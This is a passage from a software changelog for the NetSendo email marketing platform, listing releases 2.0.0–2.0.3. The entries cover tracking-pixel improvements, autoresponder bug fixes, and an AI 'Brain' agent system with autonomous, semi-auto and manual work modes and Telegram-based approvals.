  - Fixed `trackTimeOnPage()` sending `page_view` event type instead of a dedicated `engagement` event. This was further inflating page view counts with time-on-page/scroll-depth data. Renamed to `trackEngagement()` and changed event type to `engagement`.

- **Autoresponder Queue — Missing SubscriberSignedUp Events:**
  - Fixed autoresponder messages not being queued for subscribers added to lists through automations, tracked link clicks, webinar registration, subscriber preferences, CardIntel, form co-registration, resubscribe links, and CSV import. Root cause: these 10 code paths added subscribers to lists without dispatching the `SubscriberSignedUp` event, which is the sole trigger for`CreateAutoresponderQueueEntries` listener. All paths now correctly dispatch the event with unique source labels for traceability.
  - **Files fixed:** `AutomationActionExecutor` (`moveToList`, `copyToList`), `TrackingController` (`processTrackedLinkActions`), `WebinarService` (`findOrCreateSubscriber`, `addSubscriberToList`), `SubscriberPreferencesController` (`confirm`), `CardIntelService` (`addToEmailList`), `FormSubmissionService` (`handleCoregistration`), `ActivationController` (`resubscribe`), `SubscriberController` (`import`).

### Added

- **Brain — Agent Reporting & Goal Continuation:**
  - **Post-Execution Hook (`evaluatePostExecution`):** After an agent completes a plan linked to a goal, the orchestrator now automatically updates goal progress, reports completion status, and identifies the next sub-plan via `GoalPlanner::getNextAction()`.
  - **Goal-Aware Failure Handling:** Plan failures now trigger `GoalPlanner::handlePlanFailure()` which tracks failures per goal and automatically pauses goals after 3 consecutive failures.
  - **CRON Goal Progression Engine:** New step 2.7 in the CRON pipeline (`continueActiveGoals`) that finds active goals with pending sub-plans and executes the next action (autonomous mode) or sends for Telegram approval (semi-auto mode). Max 2 goals per cycle to prevent blocking.
  - **Goal Completion Telegram Reports:** When all sub-plans of a goal are completed, a detailed completion report is sent via Telegram listing all executed plans.
  - **CRON Telegram Report Enhancement:** Goal continuation results now included in the CRON cycle Telegram summary.
  - **Localization:** Added `goals.completed_report`, `goals.continued_next_plan`, and `monitor.goals_continued` translation keys in PL, EN, DE, ES.

- **Pixel v2.0 — Session Tracking:**
  - Added `session_id` (UUID) generation in the Pixel JavaScript using `sessionStorage` with a 30-minute idle timeout. Sessions are sent with every event for accurate session-based analytics (bounce rate, user journeys).
  - Database migration adds indexed `session_id` column to `pixel_events` table.
  - Backend validation and `PixelEvent` model updated to accept and store `session_id`.

- **Pixel v2.0 — SPA Navigation Tracking:**
  - Pixel now monkey-patches `history.pushState()` and `history.replaceState()`, and listens for `popstate` events to automatically track page views in Single Page Applications without any additional configuration.

- **Pixel v2.0 — UTM Parameter Extraction:**
  - Pixel automatically parses `utm_source`, `utm_medium`, `utm_campaign`, `utm_content`, and `utm_term` from the page URL and attaches them to `page_view` events via `custom_data` for marketing attribution.

- **Pixel v2.0 — Auto-Identification from Email Clicks:**
  - `TrackingController` now sets an `ns_sid` cookie (5-minute expiry, JS-readable) when a subscriber clicks a tracked link in an email. The Pixel JavaScript reads this cookie on page load and automatically calls `/identify`, bridging email tracking with website visitor tracking.

- **Pixel v2.0 — Retry Queue:**
  - Failed event requests are now saved to `localStorage` and retried on the next page load (max 3 attempts, 100-item cap), preventing data loss from transient network errors.

- **Pixel v2.0 — Rate Limiting:**
  - Added `pixel` rate limiter (200 requests/minute per IP) in `bootstrap/app.php`. Applied `throttle:pixel` middleware to all POST pixel routes (`/t/pixel/event`, `/t/pixel/identify`, `/t/pixel/batch`).

- **Pixel v2.0 — Security Improvements:**
  - Added `Secure` flag to the `ns_visitor` cookie on HTTPS connections.
  - Added page view deduplication guard to prevent multiple `page_view` events for the same URL in a single page session.

- **Pixel — Engagement Event Type (Backend):**
  - Added `TYPE_ENGAGEMENT` constant to `PixelEvent` model with explicit `engagement` category in `determineCategory()`. Engagement events do not trigger automation dispatches (intentional — they are metric-only).
  - Added `scroll_depth` and `custom_data` validation to `batchEvents()` endpoint.

- **Brain — Performance Tracker (Closed-Loop Feedback):**
  - **PerformanceTracker Service:** New service that automatically reviews completed campaigns (24–168 hours post-sending). Gathers metrics (open rate, click rate, unsubscribe rate, bounce rate), compares against user benchmarks (min 3 campaigns) or industry averages, and generates AI-powered insights (lessons learned, what worked, what to improve) with rule-based fallback.
  - **AiPerformanceSnapshot Model:** New Eloquent model with benchmark calculation helpers (`isAboveAverage()`, `getBenchmarkComparison()`).
  - **Database Migration:** New `ai_performance_snapshots` table for storing campaign review data.
  - **CRON Integration:** Added as Step 0.5 in the Brain CRON pipeline (between situation analysis and goal creation), ensuring the Brain learns from past performance before planning new actions.
  - **SituationAnalyzer Enhancement:** Campaign performance history injected as context step 9, with 3 new AI prompt instructions guiding the AI to reference past campaign metrics when making recommendations.
  - **Knowledge Base Integration:** Performance insights automatically saved to Knowledge Base under `insights` category for long-term learning.
  - **Monitor API:** Added `performance_snapshots` to `/brain/api/monitor` response with last 10 campaign reviews.
  - **Monitor Frontend:** New "Performance Insights" section in Monitor overview tab showing campaign metrics, benchmark indicators (green/red), and expandable AI-generated lessons (what worked / what to improve).
  - **Telegram Reports:** CRON Telegram report now includes a performance review summary with reviewed campaign names and key metrics.
  - **Localization:** Added `performance_reviewed` translation key in PL, EN, DE, ES.

- **Brain — Weekly Digest (Strategic Reports):**
  - **WeeklyDigestService:** New service generating comprehensive weekly/monthly performance digests. Aggregates campaign metrics, subscriber growth, CRM deal data, AI usage statistics, top campaigns from PerformanceTracker, goal progress, and Brain activity summary. Compares all metrics with previous period (week-over-week or month-over-month).
  - **AI Strategic Report:** Each digest includes an AI-generated executive summary with key wins, areas of concern, strategic recommendations, and focus priorities for the next period. Rule-based fallback report when AI is unavailable.
  - **CRON Auto-Send:** Digest automatically sent via Telegram at end of CRON cycle when ≥5 days since last weekly digest (or ≥25 days for monthly).
  - **Telegram Delivery:** Full Telegram formatting with auto-splitting for messages exceeding 4096 character limit.
  - **API Endpoints:** `GET /brain/api/digest` (fetch last or generate new with `?generate=true&period=week|month`), `POST /brain/api/digest/send` (generate and send via Telegram).

- **Brain — Style/Preference Memory (Phase 3):**
  - New KB categories `style_preference` and `performance_pattern` added to `KnowledgeEntry`.
  - `KnowledgeBaseService::extractStylePreferences()` — AI extracts tone, style, and formatting patterns from executed campaign/message plans.
  - `KnowledgeBaseService::extractPerformancePatterns()` — saves patterns from above-benchmark campaigns (rule-based, fast).
  - `getContext()` category maps updated so campaign and message tasks receive style/performance context.
  - Integrated into `AgentOrchestrator` (after plan execution) and `PerformanceTracker` (after snapshot save).

- **Brain — Intelligent Task Scoring (Phase 4):**
  - **TaskScorer Service:** Replaces simple high/medium/low priority filtering with 4-dimension scoring (0-100): Impact (subscriber count, category), Urgency (time since last execution), Goal Alignment (keyword similarity), Freshness (penalize recently-done similar tasks).
  - CRON pipeline now scores and sorts tasks by score (highest first) instead of filtering by priority threshold.
  - Task scores displayed in Telegram CRON reports and approval messages.

- **Brain — KPI Dashboard (Phase 5):**
  - New `GET /brain/api/kpi` endpoint returning: subscriber growth (week/week), avg OR/CTR (30d with period-over-period trends), CRM pipeline value + deal conversion, and Brain efficiency (completed plans / total).
  - Monitor overview tab now shows 5 KPI cards at the top with trend indicators (↑↓→) and color-coded efficiency.

- **Brain — Campaign Calendar (Phase 6):**
  - **CampaignCalendarService:** AI-powered weekly campaign planning based on active goals, audience size, and past performance.
  - **Database migration:** New `ai_campaign_calendar` table with fields for planned date, campaign type, topic, target audience, and status (draft/approved/executed/skipped).
  - **AiCampaignCalendar model** with scopes for user, upcoming, week, and status.
  - CRON pipeline auto-generates next week's calendar when none exists.
  - SituationAnalyzer injects upcoming calendar entries as AI context (step 10).

- **Brain — Telegram UX (Phase 7):**
  - `/goals` — Lists active goals with progress bars (▓░) and priority indicators.
  - `/report` — Generates and sends the latest weekly digest summary with recommendations.
  - `/kpi` — Quick KPI snapshot (subscribers, OR, CTR, Brain efficiency).
  - `/calendar` — Shows upcoming planned campaigns with type emojis and statuses.
  - Updated `/help` to include all new commands.

## [2.0.3] – Short Description

**Release date:** 2026-02-21

### Added

- **Brain — Full Automation Management (SegmentationAgent):**
  - **5 New Executors:** `create_automation` (creates `AutomationRule` with trigger, actions, conditions, rate limiting), `update_automation` (modifies any fields), `toggle_automation` (enable/disable), `delete_automation` (with system rule protection), `list_automations` (full list with stats and execution counts).
  - **Enriched AI Context:** Plan prompt now includes all 30+ available trigger events, 18 action types, 15+ condition types, and the user's existing automations — enabling AI to make informed automation decisions.
  - **Validation:** Trigger event validation, empty actions check, system rule deletion protection.

- **Brain — A/B Test Management (CampaignAgent):**
  - **3 New Executors:** `create_ab_test` (creates `AbTest` + `AbTestVariant` records with type, sample %, auto-winner, up to 5 variants), `check_ab_results` (displays per-variant open rate, click rate, CTOR with winner determination), `list_ab_tests` (lists all tests with status, type, metric, and winner).
  - **Smart Message Linking:** `create_ab_test` automatically finds the message from a previous `create_message` step if no explicit `message_id` is provided.
  - Removed `create_automation` from CampaignAgent prompt (now handled by SegmentationAgent).

- **Brain — Auto-Context Enrichment (AgentOrchestrator):**
  - `gatherAutoContext()` now provides automation data (total/active count + top 5 rules with names/triggers) for segmentation/campaign/analytics agents.
  - `gatherAutoContext()` now provides A/B test data (running/completed counts) for campaign/message/analytics agents.

- **Localization:**
  - Added 30+ new translation keys for automation management (`automation_created`, `automation_updated`, `automation_toggled`, `automation_deleted`, `automation_list_header`, `automation_active`, `automation_inactive`, error messages) and A/B tests (`ab_test_created`, `ab_results_header`, `ab_list_header`, `ab_winner`, `ab_still_running`, etc.) in PL, EN, DE, ES.

- **Brain — Goal Proposals via Telegram (Semi-Auto Mode):**
  - In semi-auto mode, CRON-generated goals are now **proposed** to the user via Telegram with ✅ Approve / ❌ Reject buttons instead of being silently created.
  - Each proposal stored as `AiPendingApproval` with 48h expiry. On approval, goal is created via `GoalPlanner`.
  - Autonomous mode unchanged (creates goals immediately).

- **Brain — CRM Contact Targeting in Campaigns (CampaignAgent):**
  - `select_audience` now supports `crm_contact_ids` (direct CRM contact IDs) and `crm_segment` (`hot_leads`, `warm`, `cold`, `all`) for targeting CRM contacts alongside mailing lists.
  - AI prompt now always includes **available mailing lists with IDs and subscriber counts** and **CRM contact segment counts** (hot leads, qualified, cold) so AI can make precise audience selections.
  - `buildAvailableListsContext()` and `buildCrmSegmentsContext()` helper methods for prompt enrichment.

- **Brain — Real Campaign Scheduling (CampaignAgent):**
  - `schedule_send` now actually schedules messages: sets `scheduled_at` from AI plan, assigns `contact_list_id`, and updates message status to `scheduled`. Falls back to draft if date is invalid.
  - Automatically picks message ID and list ID from previous plan steps (`create_message`, `select_audience`) if not specified.

- **Localization:**
  - Added goal proposal translations (`goal_proposal_title`, `goal_approved`, `goal_rejected`, `goal_expired`, `goal_invalid`) in PL, EN, DE, ES.
  - Added CRM targeting (`crm_contacts_selected`, `crm_segment_selected`) and scheduling (`schedule_created`) translations in PL, EN, DE, ES.

- **Brain Monitor — Manual Goal Management:**
  - Added **Add Goal** button ("+") in Goals tab header and empty state, opening a modal with title (required), description, and priority selector (Low/Medium/High/Urgent).
  - Added **Edit Goal** button (✏️) on each goal card for active/paused goals, opening a pre-populated edit modal.
  - Both modals use `Teleport` to render above all content with backdrop overlay.
  - Localization: Full translations for all goal management UI in PL, EN, DE, ES (`brain.goals.*` — 25 keys per locale).

- **Brain — AI Situation Analysis:**
  - **SituationAnalyzer Service:** New AI-powered strategic analysis that runs during each CRON cycle before rule-based task detection. Gathers full user context (goals, CRM, campaigns, execution history, plans) and asks AI to identify highest-impact priorities with reasoning.
  - **CRON Integration:** AI-analyzed priorities are merged with existing rule-based tasks, with AI priorities taking precedence. Analysis summary included in activity logs and Telegram reports.
  - **Monitor API:** Last situation analysis report now available via the `/brain/api/monitor` endpoint for frontend display.
  - **GoalPlanner:** Added `getGoalsSummary()` method for compact goal state snapshots.
  - **Telegram Reports:** Fixed hardcoded Polish strings; all report text now uses `__()` translation helpers.
  - **Localization:** Full translations in PL, EN, DE, ES.

- **Brain — Autonomous Mode Direct Dispatch:**
  - **`executeCronTask()`:** New method in `AgentOrchestrator` that bypasses intent classification and info gathering for CRON-generated tasks. Dispatches directly to the correct agent with auto-filled context.
  - **`gatherAutoContext()`:** Auto-collects CRM data (lists, subscribers, recent topics, hot leads, open deals) so agents have all context needed for autonomous execution without user input.
  - **Cron-Aware Agents:** `BaseAgent.needsMoreInfo()` and `CampaignAgent.needsMoreInfo()` now return `false` for cron channel, preventing autonomous tasks from blocking on user input.
  - **Auto-Context in Campaign Plans:** `CampaignAgent.plan()` enriched with auto-context block for cron tasks, including available lists, recent topics to avoid, and mandatory instructions for AI to pick concrete values.
  - **Self-Contained Task Actions:** `MarketingSalesSkill.getSuggestedTasks()` and `SituationAnalyzer` now generate detailed, self-contained action descriptions with list IDs, topics, tones, and goals — eliminating the need for agents to ask clarifying questions.
  - **Increased Token Limit:** `SituationAnalyzer` max_tokens increased from 2500 to 4000 to prevent truncated analysis reports.

- **Brain Knowledge Base — View & Edit Entries:**
  - Added **View modal** (👁) to preview the full content of a knowledge entry with metadata (source, confidence, usage count, active status).
  - Added **Edit modal** (✏️) to modify title, category, and content of existing entries with character counter and validation.
  - Table actions column now shows View, Edit, and Delete buttons per entry.

- **Telegram — Conversation Management:**
  - Added **"🆕 New conversation"** inline button under every Brain response in Telegram, allowing users to start a fresh conversation thread.
  - Added `/new` command as an alternative way to start a new conversation.
  - Default behavior unchanged: messages continue the existing conversation.
  - Localization: Full translations in PL, EN, DE, ES.

### Fixed

- **Brain Monitor — Goals List Always Empty:**
  - Fixed `GET /brain/api/goals` silently returning `{"data":[], "total": 0}` even when goals existed in the database. Root cause: `$goal->append('progress_percent')` tried to invoke a non-existent Eloquent accessor `getProgressPercentAttribute()`, throwing an exception caught by the controller's catch-all block. Removed the unnecessary `append()` call since `progress_percent` is a regular database column already included in the model's JSON output.

- **Brain MessageAgent — Incorrect Personalization Variables:**
  - Fixed `MessageAgent` using incorrect `{{first_name}}` placeholder syntax instead of the real NetSendo insert variable system (`[[fname]]`, `[[!fname]]`, `{{male|female}}`). AI-generated email content now uses the correct variable syntax that the mail sending engine actually resolves.
  - Added `getPersonalizationInstructions()` helper method with a complete reference of all available NetSendo variables (subscriber data, vocative case, gender-dependent forms, links, dates).
  - Updated all 7 prompt methods (`plan`, `advise`, `executeGenerateSubject`, `executeGenerateBody`, `executeGenerateAbVariants`, `executeImproveContent`) to include correct variable syntax and usage examples.

- **Voice Message Transcription — 422 Error:**
  - Fixed `422 Unrecognized file format` error when sending voice messages in Brain chat. Root cause: PHP temp uploads (e.g., `/tmp/phpXXXXXX`) have no file extension, causing OpenAI Whisper API to reject them. Now passes the original uploaded filename (e.g., `voice.webm`) to the Whisper API request.

- **Voice Message Language — English Instead of User Language:**
  - Fixed agent `getInfoQuestions()` methods returning hardcoded English text regardless of user language preference. Replaced with `__()` translation calls using new `brain.campaign.info_*` and `brain.research.info_*` translation keys in all 4 locales (PL, EN, DE, ES).
  - Fixed Telegram webhook context not setting Laravel locale, causing `__()` to always return English. Added `setUserLocale()` helper to `TelegramBotService` that sets `App::setLocale()` based on user's Brain language settings before processing messages.

## [2.0.2] – Short Description

**Release date:** 2026-02-20

### Added

- **Marketplace — Perplexity AI Integration Page:**
  - New dedicated marketplace page (`/marketplace/perplexity`) with hero section, features overview (deep research, company intelligence, trend analysis, content ideas), setup guide, use cases, and sidebar with resources.
  - Added Perplexity AI to marketplace active integrations grid and AI & Research category.
  - Full translations in PL, EN, DE, ES.

- **Marketplace — SerpAPI Integration Page:**
  - New dedicated marketplace page (`/marketplace/serpapi`) with hero section, features overview (Google Search, news search, knowledge graph, company lookup), setup guide, supported search types, use cases, and sidebar with resources.
  - Added SerpAPI to marketplace active integrations grid and AI & Research category.
  - Full translations in PL, EN, DE, ES.

- **NetSendo Brain — Voice Messages:**
  - **VoiceTranscriptionService:** New service for audio-to-text transcription using OpenAI Whisper API. Supports transcription from local files and remote URLs with language hints from user preferences.
  - **Brain Chat Voice Endpoint:** New `POST /brain/api/chat/voice` endpoint accepting audio file uploads (webm, ogg, mp3, mp4, m4a, wav), transcribing via Whisper, and processing through the AI orchestrator.
  - **Frontend Recording UI:** Added microphone button to Brain chat input area with MediaRecorder API integration. Features pulsing red recording indicator with elapsed time, stop button, and automatic upload on stop. Supports both `audio/webm` and `audio/ogg` formats.
  - **Telegram Voice Messages:** Extended `TelegramBotService` to detect and process incoming voice notes and audio files. Downloads via Telegram `getFile` API, transcribes through `VoiceTranscriptionService`, and forwards to the Brain orchestrator. Shows transcription preview before AI response.
  - **Localization:** Full translations for voice recording UI in PL, EN, DE, ES.
- **NetSendo Brain — Internet Research (Perplexity & SerpAPI):**
  - **WebResearchService:** New service integrating Perplexity AI for deep research with citations and SerpAPI for Google Search results. Supports company research, trend analysis, and content idea generation.
  - **ResearchAgent:** New specialist agent handling web search, deep research, competitor analysis, market trends, and content research tasks. Can save findings to the knowledge base.
  - **ResearchSkill:** New orchestrator skill that provides research-aware prompts and suggested tasks in 4 languages (EN, PL, DE, ES).
  - **Cross-Agent Research:** All agents can now leverage internet research via `BaseAgent::getResearchContext()` to enrich their planning with real-time data.
  - **Settings UI:** New "Internet Research" card in Brain Settings with Perplexity and SerpAPI key management, connection testing, and status indicators.
  - **API Key Security:** Research API keys stored encrypted in the database with masked display in the UI.
  - **Database Migration:** Added `perplexity_api_key` and `serpapi_api_key` columns to `ai_brain_settings`.
  - **Localization:** Full translations for research UI in PL, EN, DE, ES.

- **NetSendo Brain — Chat Streaming:**
  - **Real-Time Responses:** Implemented Server-Sent Events (SSE) streaming for Brain chat, providing immediate token-by-token feedback instead of waiting for full generation.
  - **Provider Support:** Updated all 6 AI providers (OpenAI, Anthropic, Gemini, Grok, Openrouter, Ollama) to support streaming via `generateTextStream()`.
  - **Reliability:** Implemented smart persistence that saves partial responses if the connection is interrupted (e.g., tab switch), ensuring no data loss.
  - **Frontend UX:** Rewrote `sendMessage()` in `Index.vue` using `fetch` and `ReadableStream` for progressive rendering with a blinking cursor indicator.
  - **Backend Architecture:** Added `streamConversation()` to `AgentOrchestrator` and `chatStream()` endpoint in `BrainController` with cURL-based non-buffered streaming.

- **NetSendo Brain — Language Support:**
  - **Language Selector UI:** Added a new "Response Language" settings card in Brain Settings with dropdown selection for Auto (UI language), English, Polski, Deutsch, Español, and a custom text input for any other language.
  - **Backend Language Resolution:** Added `resolveLanguage()` and `getLanguageName()` helpers to `AiBrainSettings` model. Default `preferred_language` changed from `'pl'` to `'auto'` (uses UI locale). Added `getLanguageInstruction()` helper in `BaseAgent` that provides dynamic language instructions to all agents.
  - **English-First Prompts:** Translated ALL hardcoded Polish prompts to English across the entire Brain service layer: `ConversationManager`, `AgentOrchestrator`, `MarketingSalesSkill`, all 6 specialist agents (`CampaignAgent`, `ListAgent`, `MessageAgent`, `CrmAgent`, `AnalyticsAgent`, `SegmentationAgent`), `KnowledgeBaseService`, and `TelegramBotService`. All AI prompts now include dynamic language instructions based on user preference.
  - **Telegram Bot:** Translated all Telegram bot messages, commands, welcome/help text, and approval buttons from Polish to English.
  - **Localization:** Full translations for language selector UI in PL, EN, DE, ES.

### Fixed

- **Brain Heredoc Syntax:**
  - Fixed a PHP 7.3+ compatibility issue in `ConversationManager.php` where a heredoc content line starting with the heredoc label (`TELEGRAM`) caused a parse error. Renamed the label to `TELEGRAM_BLOCK`.

- **Brain Monitor — Token Usage Always Zero:**
  - Fixed Brain Monitor showing `0` tokens and `$0.00` cost for all activity. Root cause: all AI providers (`generateText()`) returned only a text string, discarding the `usage` data from API responses.
  - Added `generateTextWithUsage()` method to all 6 providers (OpenAI, Anthropic, Gemini, Grok, OpenRouter, Ollama) that extracts real `tokens_input` and `tokens_output` from each provider's API response format.
  - Updated `AgentOrchestrator::handleConversation()` to use real token counts from `generateTextWithUsage()`.
  - Updated `AgentOrchestrator::streamConversation()` to estimate input and output tokens instead of hardcoding `0, 0`.

### Changed

- **Translation Management:**
  - Cleaned up `docs/TRANSLATIONS.md` by removing the outdated change log and adding a strict warning that translations should only be edited in `.json` and `.php` files, not in the documentation itself.
  - Updated `src/fix_translations.php` script to include `marketplace` translations (Perplexity AI, SerpAPI, and AI categories).

## [2.0.1] – Short Description

**Release date:** 2026-02-18

### Added

- Automatic Telegram webhook registration when saving bot token in Brain settings.
- Manual "Set Webhook" button and status feedback in Brain settings UI.
- New route `api.telegram.set-webhook` for frontend webhook management.
- Brain agent prompts now include current date/time in user's timezone (from `User.timezone`).
- Brain system prompt now defaults to the user's locale language (from `User.locale`) with auto-switch when user writes in a different language.
- Brain campaign execution now returns detailed step-by-step reports instead of just a completion count.
- **NetSendo Brain — Orchestration Monitor:**
  - **Monitor Dashboard:** New real-time dashboard (`/brain/monitor`) providing deep visibility into the AI's internal state, task execution, and agent activities.
  - **Live Status:** Real-time indicators for Brain status (Active/Idle) and individual sub-agent activity (Campaign, List, Message, CRM, Analytics, Segmentation).
  - **Execution Logs:** Comprehensive log viewer for tracking every step of the AI's decision-making process with filtering by agent and status.
  - **Cron Management:** UI controls for configuring the background orchestration schedule directly from the monitor interface.
  - **Task Visualization:** Live feed of pending and active tasks with success rates and token usage metrics.
  - **Localization:** Full translations for all monitor features in PL, EN, DE, ES.
- **NetSendo Brain — Activity Notifications:**
  - **Global Activity Bar:** Animated top bar notification in `AuthenticatedLayout` that appears across all pages when Brain agents are actively executing a plan, showing task description, progress bar, step counter, and token usage.
  - **Dashboard Orchestration Widget:** Full-width orchestration section on the Dashboard (above Activity Chart) with stats (active plans, completed today, tokens, active agents) and a live agent execution feed showing the last 5 actions with status badges and time-ago.
  - **Auto-Refresh:** Both components poll `/brain/api/monitor` every 10 seconds for real-time updates.
  - **Localization:** Full translations in PL, EN, DE, ES.
- **NetSendo Brain — Real Token Usage & Cost Tracking:**
  - **Real Token Values:** Monitor now displays actual input/output/total token counts from execution logs instead of an artificial 100,000 limit with progress bar.
  - **Cost Estimation:** Per-model cost estimation in USD based on token pricing (supports GPT-4o, GPT-4o-mini, GPT-4, Claude 3.5 Sonnet/Haiku/Opus, Gemini 2.0/1.5, and more).
  - **Per-Model Breakdown:** Collapsible detail showing tokens and cost for each AI model used today.
  - **Localization:** Full translations in PL, EN, DE, ES.
- **NetSendo Brain — Marketing & Sales Skill:**
  - **MarketingSalesSkill:** New orchestrator skill providing world-class email & SMS marketing, sales, and CRM expertise via comprehensive system prompts in 4 languages (PL, EN, DE, ES).
  - **Marketing Expertise:** Covers lead nurturing, drip campaigns, A/B testing, segmentation, CRM pipeline optimization, conversion copywriting, SMS compliance, and deliverability best practices.
  - **Dynamic Task Suggestions:** Monitor "Lista Zadań" tab now shows AI-generated task suggestions based on CRM data analysis (subscribers, hot leads, open deals, campaign history).
  - **12 Task Categories:** Lead Nurturing, Drip Campaign, Promotional Blast, SMS Marketing, A/B Testing, Segmentation, CRM Pipeline, Win-back, Analytics Report, Content Creation, List Hygiene, Follow-up Sequences.
  - **Orchestrator Integration:** Marketing skill prompt prepended to intent classification for deeper marketing understanding across all agent interactions.

### Fixed

- Fixed Telegram bot using `HTML` parse mode for Markdown messages, causing delivery failures.
- Fixed bot token resolution failure for unlinked users in self-hosted environments (added fallback to any configured token).
- Fixed Brain chat infinite loop when replying to agent info requests — user details were ignored by `needsMoreInfo()`, causing the same questions to repeat endlessly instead of proceeding to plan creation.

### Added

### Fixed

- **Brain Integration Fixes:**
  - Fixed `SyntaxError: Invalid linked format` in frontend by escaping `@BotFather` references (`{'@'}BotFather`) in all locale files (PL, EN, DE, ES). This prevents Vue I18n from interpreting `@` as a linked message token.
  - Fixed `SQLSTATE[42S01]: Table 'ai_brain_settings' already exists` error during migration by adding `Schema::hasTable()` check to `2026_02_18_120000_create_ai_brain_settings_table.php`.

### Changed

## [2.0.0] – Short Description

**Release date:** 2026-02-18

### Added

- **NetSendo Brain — Dashboard Status Widget:**
  - **Status Widget:** Added a new widget to the main Dashboard right sidebar displaying Brain's status, work mode, and knowledge base stats.
  - **Quick Chat:** Integrated quick chat input directly in the dashboard widget for asking questions to Brain without navigating away.
  - **Real-time Status:** Widget fetches live data via new `/brain/api/status` endpoint (work mode, knowledge count, telegram connection).
  - **Localization:** Full translations for the widget in PL, EN, DE, ES.

- **Telegram Marketplace Integration:**
  - **Marketplace Entry:** Added Telegram to the Marketplace active integrations list with a dedicated detail page.
  - **Integration Flow:** Users can now discover and connect Telegram from the Marketplace, redirecting to Brain settings for the handshake.
  - **Status Indicators:** Active/Inactive badges and connection details now visible in Marketplace.

### Fixed

- **Brain Settings - 401 Unauthorized:**
  - Fixed 401 errors when saving settings or generating Telegram codes in `Settings.vue`.
  - **Root Cause:** Frontend was using session cookies while API routes (`/api/v1/brain/*`) required Bearer token (`api.key` middleware).
  - **Fix:** Implemented duplicate session-authenticated web routes (`/brain/api/*`) for internal frontend usage, mirroring the API capabilities but using `web` middleware group.

### Added

- **NetSendo Brain — AI Marketing Assistant (Phase 1):**
  - **Multi-Agent Architecture:** Introduced a central AI orchestrator ("NetSendo Brain") with three specialist agents (Campaign, List, Message) that can plan, execute, and advise on marketing tasks autonomously.
  - **Three Work Modes:**
    - **Autonomous:** AI plans and executes actions automatically, reports after completion.
    - **Semi-Auto:** AI proposes an action plan with steps, waits for user approval before executing.
    - **Manual:** AI analyzes and advises; user performs all actions manually.
  - **Brain Core Services:**
    - `AgentOrchestrator` — Central brain that classifies user intent via AI (with keyword fallback), routes to specialist agents, manages execution flow, tracks token usage.
    - `ConversationManager` — Multi-channel conversation management (web, Telegram, API) with system prompt building and AI payload construction.
    - `ModeController` — Work mode management with critical action detection (e.g., `delete_all_subscribers` always requires approval) and cross-channel approval flow with 24h expiration.
    - `KnowledgeBaseService` — Bidirectional knowledge engine: users add entries manually, AI auto-enriches from conversations. Category-based context injection for AI prompts with full-text search.
  - **Specialist Agents:**
    - `CampaignAgent` — Plans campaign strategies, selects audiences, generates content, creates messages, integrates with existing `CampaignArchitectService`.
    - `ListAgent` — Creates lists, cleans bounced subscribers, tags contacts, shows statistics with context-aware AI planning.
    - `MessageAgent` — Generates email/SMS content, subject line variants, A/B test variants, improves existing content using knowledge base context.
  - **Telegram Bot Integration:**
    - Full Telegram bot with webhook processing and bot commands (`/start`, `/connect`, `/disconnect`, `/mode`, `/status`, `/help`, `/knowledge`).
    - Account linking via 8-character codes generated in the web panel.
    - Inline keyboard approval buttons for semi-auto mode action plans.
    - Bot token stored per-user in database (self-hosted pattern) with connection test endpoint.
  - **Brain API (15 endpoints):**
    - `POST /api/v1/brain/chat` — Send a message to the Brain.
    - `GET /api/v1/brain/conversations` — List conversation history.
    - `GET /api/v1/brain/conversations/{id}` — Get conversation with messages.
    - `GET/POST/PUT/DELETE /api/v1/brain/knowledge` — Full CRUD for knowledge base entries.
    - `GET /api/v1/brain/plans` — List action plans with status filtering.
    - `POST /api/v1/brain/plans/{id}/approve` — Approve or reject an action plan.
    - `GET/PUT /api/v1/brain/settings` — Get and update Brain settings.
    - `POST /api/v1/brain/telegram/link-code` — Generate Telegram link code.
    - `POST /api/v1/brain/telegram/test` — Test Telegram bot connection.
  - **Database:** 8 new tables (`ai_brain_settings`, `ai_conversations`, `ai_conversation_messages`, `knowledge_entries`, `ai_action_plans`, `ai_action_plan_steps`, `ai_pending_approvals`, `ai_execution_logs`) with full migration support.
  - **Models:** 8 new Eloquent models with relationships, scopes, and helper methods.
  - **Configuration:** Added `telegram` service config to `services.php`.
- **NetSendo Brain — Phase 2: Extended Agents:**
  - **CRM Agent (`CrmAgent`):** Full CRM management via AI — search/create contacts, update lead status, create deals in pipeline, move deal stages, create tasks with scheduling, lead score analysis, pipeline summary with deal values, company creation.
  - **Analytics Agent (`AnalyticsAgent`):** Read-only analytics engine — campaign stats (open rate, CTOR), subscriber growth/churn, trend analysis (week-over-week), campaign comparison, AI usage reports, AI-generated insight reports.
  - **Segmentation Agent (`SegmentationAgent`):** Tag distribution analysis, score-based segmentation (cold/warm/hot/super hot), AI-powered segmentation recommendations, tag creation and bulk assignment, automation performance stats.
  - **Agent Orchestrator Update:** 6 registered agents (campaign, list, message, crm, analytics, segmentation). Updated intent classification with CRM/analytics/segmentation keywords.

- **NetSendo Brain — Phase 3.1: Frontend Chat UI:**
  - **Brain Chat Page (`Brain/Index.vue`):** Full-featured AI chat interface with conversation list sidebar, message bubbles (user/AI), typing indicator, action plan preview panel, welcome screen with suggestions, and real-time message sending via Brain API.
  - **Brain Settings Page (`Brain/Settings.vue`):** Configuration UI with work mode selector (autonomous/semi-auto/manual), Telegram integration panel (connect/test/disconnect), and knowledge base management (add/edit/delete/toggle entries).
  - **Sidebar Integration:** Added "NetSendo Brain" group to the main navigation sidebar with "AI" badge, positioned after the CRM group. Updated `updateOpenGroup()` to recognize `brain.*` routes.
  - **Backend Routing:** New `BrainPageController` with Inertia rendering for `/brain` (chat) and `/brain/settings` pages. Routes registered as `brain.index` and `brain.settings`.
  - **Translations:** Added `brain.*` translation keys (~65 keys) to all 4 locale files (PL, EN, DE, ES) covering chat UI, settings, work modes, Telegram integration, and knowledge base management. Added `navigation.groups.brain` key.

- **Subscriber Search Enhancements:**
  - **Search by Subscriber ID:** Backend search in `SubscriberController` now also matches subscriber ID when the search term is numeric. Typing `123` will find subscriber #123 in addition to matching email/name/phone.
  - **Searchable List Filter:** Replaced the simple `<select>` dropdown in the subscriber list page with a searchable dropdown. Users can now filter lists by typing a name or ID, with `#id` badges displayed next to each list name.
  - **Localization:** Added `subscribers.search_list_placeholder` translation key in PL, EN, DE, ES.

### Fixed

- **Brain Agent Heredoc Syntax Error:**
  - Fixed `{json_encode()}` calls inside PHP heredoc strings across all 6 specialist agents (`CampaignAgent`, `ListAgent`, `MessageAgent`, `CrmAgent`, `AnalyticsAgent`, `SegmentationAgent`). PHP does not support function calls inside heredocs — extracted to local variables (`$intentDesc`, `$paramsJson`) before the heredoc block.

- **Docker Zombie Process Accumulation:**
